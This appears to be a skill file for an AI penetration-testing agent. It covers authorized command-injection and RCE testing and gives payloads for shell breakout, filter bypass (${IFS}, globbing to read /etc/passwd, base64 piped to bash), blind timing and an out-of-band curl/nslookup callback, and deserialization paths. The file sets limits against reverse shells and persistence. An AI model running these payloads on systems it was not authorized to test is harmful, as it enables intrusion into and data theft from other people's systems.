---
name: command-injection
description: "Invoke this skill when the task is authorized offensive testing for OS command injection or code execution: shell metacharacter breakout, space/character filter bypass, blind detection via timing or out-of-band callback, and language-specific eval/deserialization execution paths (PHP, Python, Java, Node). Use it whenever user input reaches a shell, an exec/system call, or a deserializer."
---

# Command injection / RCE: break out, prove execution, bypass the filter

A slow or different response is a lead; **command output that could only come from running it, a printed marker outside the repeated command text, or a recorded out-of-band callback** is the finding. The impact oracle (`agent/impact_judges.go`, `judgeRCE`) refuses outright when every cited answer's marker only ever appears *inside* the repeated command text (the page just echoed what you sent, never ran it) — it accepts an OS fingerprint signature (`uid=... gid=...`, a `Linux ... GNU/Linux` uname line, `Microsoft Windows [Version ...`, `nt authority\...`, a directory-listing volume serial), a recognizable account name on its own line after a `whoami`-asking payload, a printed marker via `echo`/`printf`/`write-output`/`console.log` standing apart from the command, a computed arithmetic result, a timing split, or a callback.

## Step 1: find the injection point and its shell context

Any input that could plausibly reach a shell or an `exec`/`system`/`popen`-style call: file conversion/processing features (image resize, PDF generation, video thumbnailing — these commonly shell out to ImageMagick/ffmpeg/LibreOffice), network diagnostic tools the app exposes (ping, traceroute, DNS lookup, "test connection"), filename/path parameters passed to a CLI tool, git/SVN webhook or deploy-key features, and any report/export feature. Note the host OS (Linux shell vs. Windows `cmd`/PowerShell) from response headers, error pages, or prior recon — payload syntax differs completely between them.

## Step 2: confirm with the cheapest signal first

1. **Metacharacter breakout.** Depending on how input is concatenated into the command line: `; id`, `| id`, `&& id`, `|| id` (Linux), `& whoami`, `| whoami` (Windows `cmd`), backtick or `$(...)` substitution (`` `id` ``, `$(id)`) when input lands inside a quoted argument rather than at the end of the command line. Confirm with a command whose output is unambiguous (`id`, `whoami`, `ver`/`systeminfo` on Windows) rather than a side-effect-only command, so the answer itself proves it.
2. **Printed marker**, when direct fingerprint commands are filtered but arbitrary output isn't: `echo artex-rce-<random>` (Linux) or `echo artex-rce-<random>` (Windows `cmd` too) — a marker of 6+ characters appearing in the answer *outside* where the command text itself was echoed is accepted; a marker that only shows up as part of the repeated command text proves nothing and is exactly what the oracle refuses on.
3. **Computed value**, when output is filtered but execution happens: an arithmetic shell expansion (`$((491*487))` Linux, `set /a 491*487` Windows) whose 3+ digit result appears in the answer where no arithmetic was asked for elsewhere — same discipline as the `ssti` skill's computed-result bar, for the same reason (a short result can appear by coincidence).
4. **Time-based blind**, when nothing is reflected: `; sleep 5` / `$(sleep 5)` (Linux), `& ping -n 6 127.0.0.1` (Windows, no `sleep` built-in), always paired with a `sleep 0`/no-delay control and a repeated plain baseline — same control-pair discipline as `sqli`'s time-based step.
5. **Out-of-band**, when the response channel is fully detached (async job, no timing signal reaches you): `; curl http://<canary>.<dnslog>/` or `; nslookup <canary>.<dnslog>` (Linux), `& nslookup <canary>.<dnslog>` (Windows) via the `dnslog` tool, never a public callback service.

## Step 3: when metacharacters are filtered

- **Space filtering**: `${IFS}` or `${IFS}$9` in place of a literal space (`cat${IFS}/etc/passwd`), a tab character, or brace expansion that needs no space at all (`{cat,/etc/passwd}`).
- **Character blacklist**: alternate command-separators (`;` blocked → try `\n`, `%0a` where the input reaches a context that executes line-by-line, or chain via `&&`/`||` instead), backtick vs. `$()` substitution (often only one is filtered), quote-breaking variable tricks to reconstruct a blocked keyword (`c${cmd:0:0}at`, `w'h'o'am'i`), wildcard globbing to spell a path without the literal characters (`/???/??t /???/p???wd` for `cat /etc/passwd` depending on path length), case variation where the filter is case-sensitive, or base64-encoding the full command and piping to the interpreter (`echo <base64>|base64${IFS}-d|bash`) once any execution primitive at all is confirmed.
- **When the target answers 403/406 specifically on the payload** (a WAF, not the app's own validation): use `RawHTTP`'s `waf_differential {benign_baseline, blocked_probe}` exactly as the `xss`/`sqli`/`ssrf` skills do, rather than hand-iterating bypass strings.

## Step 4: code execution beyond a shell (language-specific)

- **PHP**: `eval`/`assert` on user input, `system`/`exec`/`passthru`/`shell_exec`/`popen` reached indirectly through a templating or "dynamic function call" feature, `preg_replace` with the (removed in PHP 7+, but still found in old code) `/e` modifier, and `unserialize()` on user-controlled data with a known gadget chain in a loaded class (PHPGGC-style) — treat deserialization as its own confirmation step: a gadget chain succeeding is proven the same way as any other RCE, by its output or callback, not by the serialized payload merely being accepted.
- **Python**: `eval`/`exec` on user input, `pickle.loads`/`yaml.load` (unsafe loader) on user-controlled data reaching a `__reduce__` gadget, `subprocess` calls built from unsanitized input (same shell-metacharacter rules as Step 1 when `shell=True`).
- **Java**: deserialization of user-controlled `ObjectInputStream` data with a known gadget chain (ysoserial-style, matched to the libraries actually on the classpath — don't fire a gadget blind), Spring SpEL evaluation of user input (overlaps with the `ssti`/Thymeleaf path in the `ssti` skill), `ProcessBuilder`/`Runtime.exec` reached through a reflection-based gadget.
- **Node.js**: `eval`/`Function()`/`vm.runInContext` on user input (a VM "sandbox" that doesn't actually isolate `process` is a common escape), `child_process.exec` built from unsanitized input (shell rules as Step 1 again), template-engine SSTI chains documented in the `ssti` skill.

## Step 5: proving impact after confirmation, without building a C2 channel

Once Step 2 has already confirmed execution, resist the pull to escalate into a reverse shell, a persistence mechanism, or any lasting foothold — that is a different category of activity than what this skill (or ARTEX generally) is built for, and almost every bug bounty program's rules explicitly forbid it regardless of how cleanly it could be done. What actually strengthens a report instead:

- **Read, don't hold open**: one or two more identifying commands beyond Step 2's confirmation — `id`/`whoami` plus, where useful, `hostname`, `pwd`, or a version string — to state the privilege level reached (root vs. an unprivileged service account changes severity materially) and whether a container/sandbox boundary is visible (a `.dockerenv` file, a container-shaped hostname, a cgroup path in `/proc/self/cgroup`) so the report states the actual blast radius instead of assuming the worst.
- **Prefer a callback over a shell** when the target doesn't reflect command output at all: a `dnslog` callback already proves the primitive (Step 2's blind case) without needing anything resembling an interactive channel.
- **State severity from what was actually reached**, not from what a real attacker could theoretically do next — "root on the application container" and "root on the host, reachable from every other tenant" are different findings; only report the stronger one if you have evidence for it (a mounted host path, a cloud-metadata service reachable from inside, confirmed via the `ssrf` skill's Step 2), not because root access makes it plausible.
- Never leave anything running: no reverse shell left connected, no cron job, no webshell file, no added SSH key or user — the proof is the command's output or callback, already captured as evidence; nothing needs to persist after that.

## Boundaries

- Run only identifying, non-destructive commands as proof (`id`, `whoami`, `hostname`, a version string) — never a destructive command, and never pivot beyond the single host/process needed to prove the primitive without separate authorization for that pivot.
- A gadget chain (deserialization) is tried only once the library/version on the classpath is actually known, not fired speculatively across every public gadget.
- OOB callbacks use `dnslog`, never a public callback service, same as every other skill this session.
- Never establish a reverse shell, implant, or any other persistent/C2-style channel — Step 5 above is the ceiling for impact proof here, not a stepping stone to one.

## Reporting bar

Cite the request and the answer holding the OS fingerprint signature, the printed marker standing apart from the repeated command, the computed result, the timing pair with its control, or the `dnslog` callback record. `judgeRCE` refuses outright when a marker only ever shows up inside the echoed command text in every cited answer — don't cite a request whose "proof" is simply the page politely reflecting what you sent.

## References

- PortSwigger Web Security Academy, OS command injection: the metacharacter and blind-detection methodology Steps 1–2 and 4 follow.
- HackTricks, Command Injection: the filter-bypass catalog (`${IFS}`, globbing, base64 piping) Step 3 draws from.
- `sqli`/`ssti` skills: the time-based control-pair and computed-result confirmation discipline reused here.
